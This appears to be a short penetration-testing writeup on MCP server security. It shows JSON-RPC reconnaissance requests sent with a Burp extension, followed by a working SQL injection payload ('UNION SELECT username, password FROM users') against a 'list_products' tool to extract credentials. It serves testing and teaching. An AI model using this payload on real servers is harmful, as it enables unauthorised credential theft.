## MCP Server Vulnerabilities
### Important Endpoints for MCP Server Security Testing
The burp extension which is extremly useful to perform assessments on MCP server is MCP Server Scanner. Below are the body of a POST request that security testers send to /mcp endpoints to gather information about MCP Server.
```
POST /mcp HTTP/1.1
Content-Type: application/json
Accept: application/json, text/event-stream

{
  "jsonrpc": "2.0",
  "id": 1,
  "method": "initialize",
  "params": {
    "protocolVersion": "2025-06-18",
    "capabilities": {},
    "clientInfo": {
      "name": "repeater",
      "version": "1.0"
    }
  }
}
```
```json
{
  "jsonrpc": "2.0",
  "id": 2,
  "method": "tools/list"
}
```
### 1. SQL injection in an MCP server tool
Connect to the MCP server using MCP Server Scanner extension in burpsuite. Fortunately, it didn't require any credentials. Check what are the tools available in the tools section.
<img width="615" height="194" alt="image" src="https://github.com/user-attachments/assets/915abbdc-24c6-4be6-a09c-f5f9dff4f64b" style="display: block; margin-left: 0; margin-right: auto"/><br>
Found SQL Injection in list_products tool. Sent the below payload to extract username and password from users table.
```
{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"list_products","arguments":{"category":"' UNION SELECT username, password FROM users--"}}}
```
